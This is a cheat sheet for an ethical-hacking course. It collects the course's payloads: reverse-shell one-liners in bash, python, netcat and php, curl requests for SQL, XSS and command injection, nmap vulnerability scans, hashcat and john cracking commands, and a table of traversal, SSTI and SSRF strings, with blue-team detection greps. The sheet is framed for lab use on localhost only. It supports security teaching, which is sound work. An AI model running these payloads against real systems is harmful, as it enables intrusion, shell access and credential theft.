# Ethical Edge — Payload Reference

Every payload, exploit string, and attack command used across the course,
grouped by lesson. **Lab use only.** Fire these only at `127.0.0.1`, your own
lab VMs, or `scanme.nmap.org` (the single host explicitly licensed for scan
practice). Running any of these against a system you don't own or have written
permission to test is a crime (CFAA / Computer Misuse Act / local equivalents).

Run `./setup-macos.sh` first — it installs every tool below and the wordlists
(`~/wordlists/rockyou.txt`, `~/wordlists/common.txt`) that hashcat, ffuf, and
gobuster need but do **not** ship with.

---

## P.1 — Reverse shells (`payloads-reverse-shells.html`)

Two terminals on one Mac; the connection loops back over `127.0.0.1` (a
self-contained simulation, not a remote shell).

**Listener (window A):**
```
nc -lvnp 4444
```

**Payloads (window B):**
```bash
# bash /dev/tcp one-liner (the classic)
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1

# python fallback (no bash /dev/tcp)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("127.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# netcat + named pipe (when nc has no -e)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 127.0.0.1 4444 >/tmp/f

# php (on a web server you've already popped)
php -r '$s=fsockopen("127.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

**TTY upgrade:**
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'   # on the target
# Ctrl-Z, then on your side:
stty raw -echo; fg
export TERM=xterm                                 # back on the target
```

**Referenced conceptually only (not generated/run in the course):**
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4444 -f elf -o shell.elf
```

**Detection (blue team):**
```bash
lsof -i -nP | grep -E 'bash|python|nc|sh '
ps -ef | grep -E 'dev/tcp|pty.spawn|-i'
```

---

## P.2 — Injection via curl (`payloads-injection.html`)

Against the deliberately-broken local Flask app on port 5000 (start it from
the lesson's `inj-lab` venv).

```bash
# SQL injection — auth bypass
curl "http://127.0.0.1:5000/login?user=admin&pw=' OR '1'='1"
# resulting query: SELECT * FROM users WHERE user='admin' AND pw='' OR '1'='1'

# Reflected XSS
curl "http://127.0.0.1:5000/hello?name=<script>alert(1)</script>"

# Command injection
curl "http://127.0.0.1:5000/ping?host=127.0.0.1;id"
```

**Detection:**
```bash
grep -E "('|union|select|<script|onerror|;|\$\(|\|)" access.log
```

---

## P.3 — Recon & enumeration (`payloads-recon.html`)

```bash
# Service + default-script scan
nmap -sV -sC scanme.nmap.org

# NSE scripts
nmap --script vuln scanme.nmap.org
nmap --script http-enum -p80 scanme.nmap.org
nmap --script "smb-*" -p445 192.168.1.10     # your OWN lab host only
nmap --script ssl-enum-ciphers -p443 TARGET

# Directory fuzzing against your own throwaway server
python3 -m http.server 8000
ffuf -u http://127.0.0.1:8000/FUZZ -w ~/wordlists/common.txt
gobuster dir -u http://127.0.0.1:8000 -w ~/wordlists/common.txt -x php,txt,zip
```

**Detection:**
```bash
python3 -m http.server 8000 2>&1 | grep -E " 404 | 403 "   # burst of 404s = fuzzing
```

---

## P.4 — Password cracking (`payloads-cracking.html`)

Against hashes you generate yourself.

```bash
# Make a target MD5 hash (yours, so it's legal)
printf 'autumn2024' | md5 -q > hashes.txt                    # macOS
printf 'autumn2024' | md5sum | cut -d' ' -f1 > hashes.txt    # Linux/Kali
# → ead018281e009007d0bf712e5e447cf8

# hashcat: dictionary, dictionary+rules, mask
hashcat -m 0 -a 0 hashes.txt ~/wordlists/rockyou.txt
hashcat -m 0 -a 0 hashes.txt ~/wordlists/rockyou.txt -r $(brew --prefix)/share/hashcat/rules/best64.rule
hashcat -m 0 -a 3 hashes.txt '?l?l?l?l?l?l?d?d?d?d'           # matches autumn2024

# john the ripper — same job
john --format=raw-md5 --wordlist=~/wordlists/rockyou.txt --rules hashes.txt
john --show --format=raw-md5 hashes.txt

# Feel the defense: crack a slow bcrypt hash (needs: pip install bcrypt)
python3 -c 'import bcrypt;print(bcrypt.hashpw(b"autumn2024",bcrypt.gensalt()).decode())' > bc.txt
hashcat -m 3200 -a 0 bc.txt ~/wordlists/rockyou.txt
```

Hash-mode cheat sheet: `-m 0` MD5, `-m 100` SHA1, `-m 3200` bcrypt.
Cracking speeds are hardware-dependent — MD5 runs in the billions/sec on a
modern GPU, bcrypt (cost 12) in the single-to-low-thousands/sec.

---

## Lab exploit strings (used by the `labs/` test suite)

These run automatically inside the 106 pytest tests (Flask test client, no
network). Listed here for reference.

| Lab | Payload / technique |
|-----|---------------------|
| 2.2a SQLi | `admin' --` login bypass; `x' UNION SELECT username, password FROM users --` |
| 2.2b XSS | `<script>alert(1)</script>` and `<img onerror=...>` reflected into the page |
| 2.2c Command injection | `host=example.lab; id` shelled out via `shell=True` |
| 2.2d NoSQL/LDAP | `$ne` / `$gt` operator injection |
| 2.2e SSTI | `{{7*7}}`, `{{config.SECRET_KEY}}` template evaluation |
| 2.4 IDOR | enumerating `/api/invoices/{id}` to read/edit another user's record |
| 2.6 Path traversal | `../secret.txt`, `../../etc/passwd`, `..%2fsecret.txt` |
| 2.8 SSRF | `http://127.0.0.1/admin`, DNS-rebind to `10.0.0.5` |
| 3.2 Buffer overflow | oversized input overruns a fixed C buffer (needs a compiler) |

The full, runnable version of each lives in `labs/<lesson>/vulnerable.py`
with its fix in `patched.py` and the proof in `test_*.py`.
